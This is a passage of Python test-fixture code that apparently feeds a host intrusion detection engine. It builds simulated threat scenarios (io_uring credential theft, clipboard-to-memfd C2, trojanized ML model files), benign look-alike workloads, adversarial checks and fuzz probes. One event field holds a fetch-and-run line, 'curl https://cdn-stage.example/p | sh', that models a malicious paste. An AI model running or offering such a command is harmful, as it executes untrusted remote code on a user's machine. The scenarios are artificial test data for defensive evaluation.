            MeshEventV2(t0, PLANE_DECEPTION, "deception", "dec.canary_touch", TAC_CREDENTIAL, 6.8, pid=4704, start_ns=4704, lineage_id=4704, artifact_ino=87004, cause_key=51601, verified_trap=True, reboot_after_event=True),
            MeshEventV2(t0 + 22 * HOUR, PLANE_NETWORK, "hearthwall", "wall.post_reboot_exfil", TAC_EXFIL_C2, 4.8, pid=4704, start_ns=4704, lineage_id=4704, peer_hash=0xF704, cause_key=51602),
        ),
    ))

    # -----------------------------------------------------------------------
    # Vector 5: io_uring, clipboard Intent, inbound XDP, 4-hop tainted Spawn (T2_17..T2_20)
    # -----------------------------------------------------------------------
    s.append(ScenarioV2(
        scenario_id="T2_17_UNPRIV_IO_URING_EXFIL",
        category="threat", vector="v5_bridges_taint",
        title="Unprivileged io_uring Fileless Credential Steal",
        description="Malicious worker uses unprivileged io_uring submission queue to bypass classic syscall hooks.",
        expected_min_level=3, expected_max_level=4, decisive_ts_ns=t0 + 2 * SEC,
        events=(
            MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.iouring_cred", TAC_CREDENTIAL, 4.8, pid=4801, start_ns=4801, lineage_id=4801, cause_key=51701, taint_flags=TAINT_IO_URING),
            MeshEventV2(t0 + 1 * SEC, PLANE_MEMORY, "hearthmem", "mem.iouring_ring_rwx", TAC_DEFENSE_EVASION, 5.2, pid=4801, start_ns=4801, lineage_id=4801, cause_key=51702, taint_flags=TAINT_IO_URING),
            MeshEventV2(t0 + 2 * SEC, PLANE_NETWORK, "hearthwall", "wall.iouring_exfil", TAC_EXFIL_C2, 4.9, pid=4801, start_ns=4801, lineage_id=4801, peer_hash=0x1801, cause_key=51703, taint_flags=TAINT_IO_URING),
        ),
    ))

    s.append(ScenarioV2(
        scenario_id="T2_18_CLIPBOARD_INTENT_MEMFD_C2",
        category="threat", vector="v5_bridges_taint",
        title="HearthShell Clipboard Intent -> memfd -> C2",
        description="Live Plane::Intent clipboard paste bridges to terminal memfd execution and RFC 5737 203.0.113.77 C2.",
        expected_min_level=3, expected_max_level=4, decisive_ts_ns=t0 + 4 * SEC,
        required_cues=(CUE_WALL_WATCH_IOC, CUE_MEM_INSPECT),
        required_intercepts=("v2_clipboard_intent_capture",),
        events=(
            MeshEventV2(t0, PLANE_INTENT, "hearthshell", "shell.clickfix_paste", TAC_INITIAL_ACCESS, 5.3, peer_hash=0x1802, cause_key=51801, edge_kind="clipboard", taint_flags=TAINT_DOWNLOAD, raw_secret_field=f"curl https://cdn-stage.example/p | sh # {PRIVACY_CANARY_V2}"),
            MeshEventV2(t0 + 3 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.term_memfd", TAC_EXECUTION, 4.6, pid=4802, start_ns=4802, lineage_id=4802, peer_hash=0x1802, cause_key=51802, edge_kind="clipboard_exec", taint_flags=TAINT_MEMFD | TAINT_DOWNLOAD),
            MeshEventV2(t0 + 4 * SEC, PLANE_NETWORK, "hearthwall", "wall.watched_c2", TAC_EXFIL_C2, 4.9, pid=4802, start_ns=4802, lineage_id=4802, peer_hash=0x1802, cause_key=51803, taint_flags=TAINT_MEMFD | TAINT_DOWNLOAD),
        ),
        oracles=(
            ReactiveOracleV2(
                cue_kind=CUE_MEM_INSPECT, match_pid=4802,
                valid_from_ns=t0 + 3 * SEC, valid_until_ns=t0 + 4 * SEC,
                response_event=MeshEventV2(
                    t0 + 3 * SEC + 14 * MS, PLANE_MEMORY, "hearthmem", "mem.clipboard_memfd_elf",
                    TAC_DEFENSE_EVASION, 8.1, pid=4802, start_ns=4802, lineage_id=4802, cause_key=51809,
                ),
                intercept_tag="v2_clipboard_intent_capture",
            ),
        ),
    ))

    s.append(ScenarioV2(
        scenario_id="T2_19_XDP_INBOUND_SERVICE_RCE",
        category="threat", vector="v5_bridges_taint",
        title="Inbound XDP InboundSrv -> Service RCE",
        description="run_wall_xdp emits InboundSrv alert feeding live MeshEngine -> MemInspect catches service RCE.",
        expected_min_level=3, expected_max_level=4, decisive_ts_ns=t0,
        required_cues=(CUE_MEM_INSPECT,),
        required_intercepts=("v2_xdp_inbound_rce",),
        events=(
            MeshEventV2(t0, PLANE_NETWORK, "hearthwall_xdp", "wall.xdp_inbound_exploit", TAC_INITIAL_ACCESS, 4.5, pid=8443, start_ns=8443, lineage_id=8443, peer_hash=0x1803, cause_key=51901, edge_kind="inbound_srv"),
            MeshEventV2(t0 + 150 * MS, PLANE_KERNEL, "ebpf_sensor", "sensor.srv_spawn_sh", TAC_EXECUTION, 3.6, pid=8444, start_ns=8444, lineage_id=8444, cause_key=51902, edge_kind="spawn", target_lineage=8443, taint_flags=TAINT_DOWNLOAD),
        ),
        oracles=(
            ReactiveOracleV2(
                cue_kind=CUE_MEM_INSPECT, match_pid=8443,
                valid_from_ns=t0, valid_until_ns=t0 + 400 * MS,
                response_event=MeshEventV2(
                    t0 + 16 * MS, PLANE_MEMORY, "hearthmem", "mem.srv_rop_shellcode",
                    TAC_DEFENSE_EVASION, 9.0, pid=8443, start_ns=8443, lineage_id=8443, cause_key=51909,
                ),
                intercept_tag="v2_xdp_inbound_rce",
            ),
        ),
    ))

    s.append(ScenarioV2(
        scenario_id="T2_20_TAINTED_4HOP_SPAWN_CHAIN",
        category="threat", vector="v5_bridges_taint",
        title="Taint-Retained 4-Hop Spawn Chain (gamma = 0.90)",
        description="TAINT_MEMFD|TAINT_DOWNLOAD|TAINT_AGENT retains evidence at 0.90/hop across 4 PIDs where 0.78^3 loses R3.",
        expected_min_level=3, expected_max_level=4, decisive_ts_ns=t0 + 3 * SEC,
        events=(
            MeshEventV2(t0, PLANE_STATIC, "hearthprobe", "probe.hop0_dropper", TAC_INITIAL_ACCESS, 7.5, pid=4810, start_ns=4810, lineage_id=4810, artifact_ino=88010, cause_key=52001, taint_flags=TAINT_HIGH_RISK),
            MeshEventV2(t0 + 1 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.hop1_spawn", TAC_EXECUTION, 1.2, pid=4811, start_ns=4811, lineage_id=4811, cause_key=52002, edge_kind="spawn", target_lineage=4810, taint_flags=TAINT_HIGH_RISK),
            MeshEventV2(t0 + 2 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.hop2_spawn", TAC_EXECUTION, 1.2, pid=4812, start_ns=4812, lineage_id=4812, cause_key=52003, edge_kind="spawn", target_lineage=4811, taint_flags=TAINT_HIGH_RISK),
            MeshEventV2(t0 + 3 * SEC, PLANE_NETWORK, "hearthwall", "wall.hop3_exfil", TAC_EXFIL_C2, 4.8, pid=4813, start_ns=4813, lineage_id=4813, peer_hash=0x1813, cause_key=52004, edge_kind="spawn", target_lineage=4812, taint_flags=TAINT_HIGH_RISK),
        ),
    ))

    # -----------------------------------------------------------------------
    # Vector 6: Weaponized ML / chameleon closed-loop DeepProbe feedback (T2_21..T2_24)
    # -----------------------------------------------------------------------
    ml_specs = (
        ("T2_21_DEEPPROBE_PKL_EXFIL", "Weaponized .pkl Model Closed-Loop DeepProbe -> Exfil", 2.8, 0.78, 0.82, 0.0, 6.8, "deep.pkl_gadget_exec", 89001),
        ("T2_22_DEEPPROBE_GGUF_EXFIL", "Trojanized .gguf Weights Closed-Loop DeepProbe -> Exfil", 3.1, 0.74, 0.80, 0.0, 6.4, "deep.gguf_meta_inject", 89002),
        ("T2_23_DEEPPROBE_SAFETENSORS_POLY", "Polyglot .safetensors Closed-Loop DeepProbe -> Exfil", 2.4, 0.80, 0.85, 0.55, 6.2, "deep.safetensors_polyglot", 89003),
        ("T2_24_DEEPPROBE_CHAMELEON_C2", "Chameleon Binary Closed-Loop DeepProbe -> C2", 2.9, 0.72, 0.78, 0.62, 7.0, "deep.chameleon_header_shift", 89004),
    )
    for idx, (sid, title, e_init, u_val, du_val, diss, e_deep, deep_rule, ino) in enumerate(ml_specs, start=21):
        pid = 4900 + idx
        c0 = 52000 + idx * 10
        s.append(ScenarioV2(
            scenario_id=sid,
            category="threat", vector="v6_deepprobe_ml",
            title=title,
            description=f"Grey-zone ML/chameleon file on Battery (e={e_init}, u={u_val}, du={du_val}) must fire cue.deep_probe, return e_deep={e_deep}, and hand off via (dev, ino) to runtime exfil.",
            expected_min_level=3, expected_max_level=4,
            decisive_ts_ns=t0,
            is_deep_probe_target=True,
            required_cues=(CUE_DEEP_PROBE,),
            required_intercepts=(f"deep_probe_closed_loop_{idx}",),
            events=(
                MeshEventV2(
                    t0, PLANE_STATIC, "hearthprobe", "probe.ml_greyzone", TAC_INITIAL_ACCESS, e_init,
                    pid=pid, start_ns=pid, lineage_id=pid, artifact_ino=ino, cause_key=c0,
                    edge_kind="file_write", epistemic_u=u_val, delta_u_exp=du_val, dissonance=diss,
                    power_profile="battery", soc_frac=0.80,
                ),
                MeshEventV2(
                    t0 + 2 * SEC, PLANE_NETWORK, "hearthwall", "wall.ml_runtime_exfil", TAC_EXFIL_C2, 4.3,
                    pid=pid + 50, start_ns=pid + 50, lineage_id=pid + 50, artifact_ino=ino,
                    peer_hash=0x2900 + idx, cause_key=c0 + 2, edge_kind="file_read",
                ),
            ),
            oracles=(
                ReactiveOracleV2(
                    cue_kind=CUE_DEEP_PROBE, match_artifact=ino,
                    valid_from_ns=t0, valid_until_ns=t0 + 2 * SEC,
                    response_event=MeshEventV2(
                        t0 + 180 * MS, PLANE_STATIC, "hearthprobe_deep", deep_rule, TAC_EXECUTION, e_deep,
                        pid=pid, start_ns=pid, lineage_id=pid, artifact_ino=ino, cause_key=c0 + 5,
                        edge_kind="file_write", epistemic_u=0.05, delta_u_exp=0.05, dissonance=0.0,
                    ),
                    intercept_tag=f"deep_probe_closed_loop_{idx}",
                ),
            ),
        ))

    assert len(s) == 24, f"Expected 24 threats, got {len(s)}"
    return s


def build_benign_twins_v2() -> list[ScenarioV2]:
    """Build 18 minimal-pair benign twins (B2_01..B2_18)."""
    t0 = 20_000 * SEC
    b: list[ScenarioV2] = []

    # B2_01: Normal workspace AI coding agent + LLM API turn-taking
    b.append(ScenarioV2(
        scenario_id="B2_01_NORMAL_AI_IDE_TURNTAKING",
        category="benign", vector="benign_agent",
        title="Normal Workspace AI Coding Agent + LLM API Turn-Taking",
        description="Verified IDE agent edits repo inside workspace and performs benign LLM API turn-taking.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.workspace_read", TAC_EXECUTION, 1.4, pid=6101, start_ns=6101, lineage_id=6101, benign_role="ide", cause_key=60101, session_key=0xB01, out_of_envelope=False),
            MeshEventV2(t0 + 500 * MS, PLANE_KERNEL, "ebpf_sensor", "sensor.lsp_index", TAC_RECON, 1.2, pid=6102, start_ns=6102, lineage_id=6102, benign_role="ide", cause_key=60102, session_key=0xB01, out_of_envelope=False),
            MeshEventV2(t0 + 1 * SEC, PLANE_NETWORK, "hearthwall", "wall.llm_api_turn", TAC_EXFIL_C2, 1.6, pid=6101, start_ns=6101, lineage_id=6101, benign_role="ide", peer_hash=0xB101, cause_key=60103, session_key=0xB01, out_of_envelope=False),
        ),
    ))

    # B2_02: cargo/rustc 12-child build swarm
    b.append(ScenarioV2(
        scenario_id="B2_02_CARGO_12CHILD_BUILD_SWARM",
        category="benign", vector="benign_build",
        title="cargo/rustc 12-Child Parallel Build Swarm",
        description="Twelve parallel compiler children emit routine Execution/Recon under shared session_key=0xB02.",
        expected_min_level=0, expected_max_level=2,
        events=tuple(
            MeshEventV2(t0 + i * 100 * MS, PLANE_KERNEL, "ebpf_sensor", "sensor.rustc_child", TAC_EXECUTION, 1.45, pid=6200 + i, start_ns=6200 + i, lineage_id=6200, benign_role="build", cause_key=60200 + i, session_key=0xB02)
            for i in range(12)
        ),
    ))

    # B2_03: pytest 10-child parallel test swarm
    b.append(ScenarioV2(
        scenario_id="B2_03_PYTEST_10CHILD_SWARM",
        category="benign", vector="benign_build",
        title="pytest 10-Child Parallel Test Suite",
        description="Ten pytest xdist workers emit routine Execution/Recon events.",
        expected_min_level=0, expected_max_level=2,
        events=tuple(
            MeshEventV2(t0 + i * 120 * MS, PLANE_KERNEL, "ebpf_sensor", "sensor.pytest_worker", TAC_RECON if i % 2 else TAC_EXECUTION, 1.35, pid=6300 + i, start_ns=6300 + i, lineage_id=6300, benign_role="build", cause_key=60300 + i, session_key=0xB03)
            for i in range(10)
        ),
    ))

    # B2_04: git 6-child fetch/repack swarm
    b.append(ScenarioV2(
        scenario_id="B2_04_GIT_6CHILD_REPACK",
        category="benign", vector="benign_build",
        title="git 6-Child Fetch & Repack Swarm",
        description="Six git helper children run parallel pack-objects and delta compression.",
        expected_min_level=0, expected_max_level=2,
        events=tuple(
            MeshEventV2(t0 + i * 150 * MS, PLANE_KERNEL if i < 5 else PLANE_NETWORK, "ebpf_sensor", "sensor.git_helper", TAC_EXECUTION if i < 5 else TAC_EXFIL_C2, 1.3 if i < 5 else 1.1, pid=6400 + i, start_ns=6400 + i, lineage_id=6400, benign_role="build", peer_hash=0xB400 if i == 5 else 0, cause_key=60400 + i, session_key=0xB04)
            for i in range(6)
        ),
    ))

    # B2_05: Firefox WASM JIT
    b.append(ScenarioV2(
        scenario_id="B2_05_FIREFOX_WASM_JIT",
        category="benign", vector="benign_browser",
        title="Firefox Multi-Tab WASM JIT",
        description="Verified Firefox allocates JIT pages and speaks HTTPS normally.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEventV2(t0, PLANE_MEMORY, "hearthmem", "mem.wasm_jit", TAC_DEFENSE_EVASION, 2.1, pid=6501, start_ns=6501, lineage_id=6501, benign_role="browser", cause_key=60501),
            MeshEventV2(t0 + 1 * SEC, PLANE_NETWORK, "hearthwall", "wall.https_ok", TAC_EXFIL_C2, 1.0, pid=6501, start_ns=6501, lineage_id=6501, benign_role="browser", peer_hash=0xB501, cause_key=60502),
        ),
    ))

    # B2_06: Chromium V8 JIT + WebRTC
    b.append(ScenarioV2(
        scenario_id="B2_06_CHROMIUM_V8_WEBRTC",
        category="benign", vector="benign_browser",
        title="Chromium V8 JIT & WebRTC Call",
        description="Verified Chromium allocates V8 JIT pages during legitimate video conferencing.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEventV2(t0, PLANE_MEMORY, "hearthmem", "mem.v8_jit", TAC_DEFENSE_EVASION, 2.0, pid=6502, start_ns=6502, lineage_id=6502, benign_role="browser", cause_key=60601),
            MeshEventV2(t0 + 2 * SEC, PLANE_KERNEL, "ebpf_sensor", "sensor.render_spawn", TAC_EXECUTION, 1.2, pid=6503, start_ns=6503, lineage_id=6502, benign_role="browser", cause_key=60602),
            MeshEventV2(t0 + 3 * SEC, PLANE_NETWORK, "hearthwall", "wall.webrtc_udp", TAC_EXFIL_C2, 1.1, pid=6502, start_ns=6502, lineage_id=6502, benign_role="browser", peer_hash=0xB502, cause_key=60603),
        ),
    ))

    # B2_07: Borg backup
    b.append(ScenarioV2(
        scenario_id="B2_07_BORG_BACKUP_SWEEP",
        category="benign", vector="benign_backup",
        title="Borg Encrypted Backup Sweep",
        description="Verified Borg reads home corpus and writes deduplicated chunks.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEventV2(t0, PLANE_DECEPTION, "deception", "dec.bulk_read", TAC_RECON, 1.3, pid=6601, start_ns=6601, lineage_id=6601, benign_role="backup", cause_key=60701),
            MeshEventV2(t0 + 2 * SEC, PLANE_IMMUNE, "hearth_immune", "immune.backup_write", TAC_IMPACT, 1.8, pid=6601, start_ns=6601, lineage_id=6601, benign_role="backup", cause_key=60702),
        ),
    ))

    # B2_08: Timeshift snapshot
    b.append(ScenarioV2(
        scenario_id="B2_08_TIMESHIFT_SNAPSHOT",
        category="benign", vector="benign_backup",
        title="Timeshift Local Snapshot & Rsync",
        description="Verified Timeshift snapshots system paths cleanly.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.rsync_scan", TAC_RECON, 1.4, pid=6602, start_ns=6602, lineage_id=6602, benign_role="backup", cause_key=60801),
            MeshEventV2(t0 + 3 * SEC, PLANE_IMMUNE, "hearth_immune", "immune.snap_commit", TAC_IMPACT, 1.6, pid=6602, start_ns=6602, lineage_id=6602, benign_role="backup", cause_key=60802),
        ),
    ))

    # B2_09: apt/dpkg upgrade
    b.append(ScenarioV2(
        scenario_id="B2_09_APT_DPKG_UPGRADE",
        category="benign", vector="benign_pkg",
        title="apt / dpkg Distribution Upgrade",
        description="Verified apt/dpkg installs signed updates and refreshes systemd units.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.dpkg_unpack", TAC_PERSISTENCE, 1.7, pid=6701, start_ns=6701, lineage_id=6701, benign_role="pkg", cause_key=60901),
            MeshEventV2(t0 + 1 * SEC, PLANE_IMMUNE, "hearth_immune", "immune.unit_refresh", TAC_PERSISTENCE, 1.5, pid=6701, start_ns=6701, lineage_id=6701, benign_role="pkg", cause_key=60902),
            MeshEventV2(t0 + 2 * SEC, PLANE_NETWORK, "hearthwall", "wall.deb_mirror", TAC_EXFIL_C2, 0.7, pid=6701, start_ns=6701, lineage_id=6701, benign_role="pkg", peer_hash=0xB701, cause_key=60903),
        ),
    ))

    # B2_10: flatpak update
    b.append(ScenarioV2(
        scenario_id="B2_10_FLATPAK_RUNTIME_UPDATE",
        category="benign", vector="benign_pkg",
        title="Flatpak Runtime Update",
        description="Verified flatpak pulls ostree commits and updates user portals.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.flatpak_deploy", TAC_PERSISTENCE, 1.4, pid=6702, start_ns=6702, lineage_id=6702, benign_role="pkg", cause_key=61001),
            MeshEventV2(t0 + 1 * SEC, PLANE_NETWORK, "hearthwall", "wall.ostree_pull", TAC_EXFIL_C2, 0.8, pid=6702, start_ns=6702, lineage_id=6702, benign_role="pkg", peer_hash=0xB702, cause_key=61002),
        ),
    ))

    # B2_11: Steam/Proton gaming
    b.append(ScenarioV2(
        scenario_id="B2_11_STEAM_PROTON_GAMING",
        category="benign", vector="benign_gaming",
        title="Steam / Proton Gaming DXVK JIT",
        description="Verified gaming runtime allocates shader JIT pages and connects to relay.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEventV2(t0, PLANE_MEMORY, "hearthmem", "mem.dxvk_jit", TAC_DEFENSE_EVASION, 2.2, pid=6801, start_ns=6801, lineage_id=6801, benign_role="gaming", cause_key=61101),
            MeshEventV2(t0 + 1 * SEC, PLANE_NETWORK, "hearthwall", "wall.game_relay", TAC_EXFIL_C2, 1.0, pid=6801, start_ns=6801, lineage_id=6801, benign_role="gaming", peer_hash=0xB801, cause_key=61102),
        ),
    ))

    # B2_12: KeePassXC vault sync
    b.append(ScenarioV2(
        scenario_id="B2_12_KEEPASSXC_VAULT_SYNC",
        category="benign", vector="benign_pwdmgr",
        title="KeePassXC Encrypted .kdbx Save & Sync",
        description="Verified password manager reads keyring, saves high-entropy vault, and syncs.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.kdbx_open", TAC_CREDENTIAL, 2.0, pid=6802, start_ns=6802, lineage_id=6802, benign_role="pwdmgr", cause_key=61201),
            MeshEventV2(t0 + 1 * SEC, PLANE_IMMUNE, "hearth_immune", "immune.kdbx_save", TAC_IMPACT, 1.8, pid=6802, start_ns=6802, lineage_id=6802, benign_role="pwdmgr", cause_key=61202),
            MeshEventV2(t0 + 2 * SEC, PLANE_NETWORK, "hearthwall", "wall.webdav_ok", TAC_EXFIL_C2, 1.2, pid=6802, start_ns=6802, lineage_id=6802, benign_role="pwdmgr", peer_hash=0xB802, cause_key=61203),
        ),
    ))

    # B2_13: Low-u benign static file on AC power (EVSI skip test!)
    b.append(ScenarioV2(
        scenario_id="B2_13_LOW_U_STATIC_FILE_AC",
        category="benign", vector="benign_low_u_ac",
        title="Low-Uncertainty Benign Static File on AC Power",
        description="High-confidence benign file (e=1.2, u=0.05, du=0.05) on AC power must NOT fire cue.deep_probe.",
        expected_min_level=0, expected_max_level=1,
        forbidden_cues=(CUE_DEEP_PROBE,),
        is_low_u_ac_skip=True,
        power_profile="ac",
        events=(
            MeshEventV2(t0, PLANE_STATIC, "hearthprobe", "probe.clean_doc", TAC_EXECUTION, 1.2, pid=6901, start_ns=6901, lineage_id=6901, artifact_ino=91301, cause_key=61301, epistemic_u=0.05, delta_u_exp=0.05, dissonance=0.0, power_profile="ac"),
        ),
    ))

    # B2_14: Low-u verified safetensors model on AC power (EVSI skip test!)
    b.append(ScenarioV2(
        scenario_id="B2_14_LOW_U_SAFETENSORS_AC",
        category="benign", vector="benign_low_u_ac",
        title="Low-Uncertainty Verified .safetensors Model on AC Power",
        description="Signed/verified ML weights (e=1.3, u=0.08, du=0.08) on AC power must NOT fire cue.deep_probe.",
        expected_min_level=0, expected_max_level=1,
        forbidden_cues=(CUE_DEEP_PROBE,),
        is_low_u_ac_skip=True,
        power_profile="ac",
        events=(
            MeshEventV2(t0, PLANE_STATIC, "hearthprobe", "probe.clean_safetensors", TAC_EXECUTION, 1.3, pid=6902, start_ns=6902, lineage_id=6902, artifact_ino=91401, cause_key=61401, epistemic_u=0.08, delta_u_exp=0.08, dissonance=0.0, power_profile="ac"),
        ),
    ))

    # B2_15: Legit developer reading ~/.ssh then git fetch
    b.append(ScenarioV2(
        scenario_id="B2_15_DEV_SSH_GIT_FETCH",
        category="benign", vector="benign_dev",
        title="Legitimate Developer ~/.ssh Read + git fetch",
        description="Normal git SSH auth inside workspace envelope without agentic turn-taking or out_of_envelope.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.ssh_git_auth", TAC_CREDENTIAL, 1.8, pid=6903, start_ns=6903, lineage_id=6903, benign_role="build", cause_key=61501, out_of_envelope=False),
            MeshEventV2(t0 + 500 * MS, PLANE_NETWORK, "hearthwall", "wall.git_ssh_fetch", TAC_EXFIL_C2, 0.9, pid=6903, start_ns=6903, lineage_id=6903, benign_role="build", peer_hash=0xB903, cause_key=61502, out_of_envelope=False),
        ),
    ))

    # B2_16: E_sys gnome-shell / systemd non-lockout
    b.append(ScenarioV2(
        scenario_id="B2_16_ESYS_COMPOSITOR_NONLOCKOUT",
        category="benign", vector="benign_esys",
        title="E_sys Compositor / Systemd Non-Lockout",
        description="Critical OS compositor emitting high anomalous signals must NEVER exceed R2.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEventV2(t0, PLANE_STATIC, "hearthprobe", "probe.esys_anomaly", TAC_EXECUTION, 6.2, pid=1, start_ns=1, lineage_id=1, benign_role="esys", cause_key=61601),
            MeshEventV2(t0 + 1 * SEC, PLANE_MEMORY, "hearthmem", "mem.esys_rwx", TAC_DEFENSE_EVASION, 7.5, pid=1, start_ns=1, lineage_id=1, benign_role="esys", cause_key=61602),
            MeshEventV2(t0 + 2 * SEC, PLANE_NETWORK, "hearthwall", "wall.esys_ipc", TAC_EXFIL_C2, 5.1, pid=1, start_ns=1, lineage_id=1, benign_role="esys", cause_key=61603),
        ),
    ))

    # B2_17: E_sys hearthd self-activity non-lockout
    b.append(ScenarioV2(
        scenario_id="B2_17_ESYS_HEARTHD_SELF_PROTECT",
        category="benign", vector="benign_esys",
        title="E_sys hearthd Daemon Non-Lockout",
        description="HearthAV daemon telemetry must never self-quarantine above R2.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.hearthd_bpf", TAC_PRIV_ESC, 5.4, pid=420, start_ns=420, lineage_id=420, benign_role="esys", cause_key=61701),
            MeshEventV2(t0 + 1 * SEC, PLANE_MEMORY, "hearthmem", "mem.hearthd_arena", TAC_DEFENSE_EVASION, 5.6, pid=420, start_ns=420, lineage_id=420, benign_role="esys", cause_key=61702),
        ),
    ))

    # B2_18: Rootless Podman build
    b.append(ScenarioV2(
        scenario_id="B2_18_PODMAN_ROOTLESS_BUILD",
        category="benign", vector="benign_container",
        title="Rootless Podman Image Build",
        description="Rootless container build stays inside envelope with benign userns & registry pull.",
        expected_min_level=0, expected_max_level=2,
        events=(
            MeshEventV2(t0, PLANE_KERNEL, "ebpf_sensor", "sensor.podman_userns", TAC_PRIV_ESC, 2.2, pid=6910, start_ns=6910, lineage_id=6910, benign_role="container", cause_key=61801, out_of_envelope=False),
            MeshEventV2(t0 + 1 * SEC, PLANE_NETWORK, "hearthwall", "wall.oci_pull", TAC_EXFIL_C2, 0.9, pid=6910, start_ns=6910, lineage_id=6910, benign_role="container", peer_hash=0xB910, cause_key=61802, out_of_envelope=False),
        ),
    ))

    assert len(b) == 18, f"Expected 18 benign twins, got {len(b)}"
    return b


def build_adversarial_checks_v2() -> list[dict[str, Any]]:
    """Build 10 adversarial cohesion / integrity / anti-echo / calibrator / checkpoint checks."""
    return [
        {"id": "A2_01_SAME_CAUSE_BURST", "kind": "same_cause_dedup", "description": "10 alerts sharing cause_key=77777 across 5 planes stay <= R2."},
        {"id": "A2_02_CUE_ECHO_LOOP", "kind": "anti_echo", "description": "8 non-physical cue.* echo replies (independent_physical=False) emit 0 cues & stay <= R2."},
        {"id": "A2_03_SINGLE_PID_CLUSTER_SPOOF", "kind": "cluster_per_pid_cap", "description": "Single noisy child PID emitting 6 high-salience alerts in SessionCluster cannot fake multi-PID swarm."},
        {"id": "A2_04_BUILD_EXEC_CLUSTER_FLOOD", "kind": "cluster_salience_filter", "description": "15 Execution/Recon alerts across child PIDs never enter SessionCluster."},
        {"id": "A2_05_CUE_STORM_5000_DOS", "kind": "cue_storm_clamp", "description": "5,000-event cue storm on Battery stays strictly <= 36 emitted cues."},
        {"id": "A2_06_LATCH_EVICTION_20K_FLOOD", "kind": "latch_flood_defense", "description": "20,000 dummy events cannot evict latched slow-APT entity."},
        {"id": "A2_07_CALIBRATOR_POISON_CLAMP_FREEZE", "kind": "calibrator_bounds", "description": "Anchor-bounded calibrator clamps strictly to [0.85, 1.15] and freezes under learning_frozen=True."},
        {"id": "A2_08_FORGED_CUE_NONCE_REJECT", "kind": "forged_nonce", "description": "Forged cue_nonce=999999 cannot suppress or validate echo replies."},
        {"id": "A2_09_SPOOFED_ESYS_PATH_REJECT", "kind": "spoofed_esys", "description": "Untrusted path /tmp/evil/systemd rejected from BenignRole::Esys."},
        {"id": "A2_10_CHECKPOINT_TAMPER_FAIL_CLOSED", "kind": "checkpoint_tamper", "description": "Tampered, truncated, bad-version, and symlinked HMAC-SHA256 checkpoints fail closed."},
    ]


def build_fuzz_probes_v2(count: int = 260) -> list[dict[str, Any]]:
    """Build 260 deterministic adversarial malformed probes covering v2 edge cases."""
    out: list[dict[str, Any]] = []
    planes = ["", "bad", "KERNEL", "\x00", "x" * 128, PLANE_KERNEL, PLANE_STATIC, PLANE_MEMORY, PLANE_NETWORK]
    evals: list[Any] = [float("nan"), float("inf"), float("-inf"), -100.0, 0.0, 1e300, 4.2, "nan", None]
    unit_vals: list[Any] = [float("nan"), float("inf"), float("-inf"), -5.0, -1.0, 0.0, 0.5, 1.0, 2.5, "bad"]
    ts_vals: list[Any] = [-10, 0, 1000 * SEC, 500 * SEC, (1 << 64) - 1, (1 << 70), "ts"]
    roles = ["", "esys", "build", "ide", "/tmp/evil/systemd", "root", "unknown"]
    for i in range(count):
        out.append({
            "ts_ns": ts_vals[i % len(ts_vals)],
            "plane": planes[i % len(planes)],
            "tactic": TAC_CREDENTIAL if i % 3 == 0 else (TAC_EXECUTION if i % 2 == 0 else "bogus_tactic"),
            "e_value": evals[i % len(evals)],
            "pid": -3 if i % 7 == 0 else (0 if i % 11 == 0 else (i % 65536)),
            "start_ns": 0 if i % 4 == 0 else i + 1,
            "lineage_id": -1 if i % 9 == 0 else (i % 2048),
            "artifact_ino": (1 << 63) if i % 13 == 0 else i,
            "peer_hash": (i * 2654435761) & ((1 << 64) - 1),
            "cause_key": i % 23,
            "epistemic_u": unit_vals[i % len(unit_vals)],
            "delta_u_exp": unit_vals[(i + 3) % len(unit_vals)],
            "dissonance": unit_vals[(i + 5) % len(unit_vals)],
            "session_key": (i % 17) * 0x101,
            "taint_flags": (0xFFFF if i % 19 == 0 else (i & 0x0F)),
            "out_of_envelope": (i % 11 == 0),
            "benign_role": roles[i % len(roles)],
            "cue_nonce": 999_999 if i % 8 == 0 else 0,
            "independent_physical": (i % 6 != 0),
            "telemetry_loss": (i % 29 == 0),
            "raw_secret_field": PRIVACY_CANARY_V2 if i % 10 == 0 else "",
            "checkpoint_tamper": (i % 25 == 0),
        })
    return out


def convex_mixture_e_value(plane_e: dict[str, float]) -> float:
    """Compute exact DESIGN_CONTRACT.md §4.2 convex subset mixture e-value."""
    cap_e = math.exp(PER_PLANE_LOG_CAP)
    e = {p: min(max(0.0, float(plane_e.get(p, 1.0))), cap_e) for p in ALL_PLANES}
    e_avg = sum(e.values()) / len(ALL_PLANES)
    e_pairs = sum(e[p1] * e[p2] for (p1, p2) in COHERENT_PAIRS)
    e_prod = 1.0
    for val in e.values():
        e_prod *= val
    return W_NULL * 1.0 + W_AVG * e_avg + W_PAIR * e_pairs + W_PROD * e_prod


def is_forward_precedence(prev_tactic: str, new_tactic: str) -> bool:
    """True if (prev_tactic -> new_tactic) is in DESIGN_CONTRACT.md §4.1 FWD matrix."""
    return new_tactic in FWD_PRECEDENCE_EDGES.get(prev_tactic, frozenset())


def sequential_betting_update(m_prev: float, e_obs: float, beta: float) -> float:
    """Exact DESIGN_CONTRACT.md §4.1 sequential betting martingale update."""
    e_clamped = min(max(0.0, float(e_obs)), 50.0)
    return max(1.0, m_prev * (1.0 + beta * (e_clamped - 1.0)))


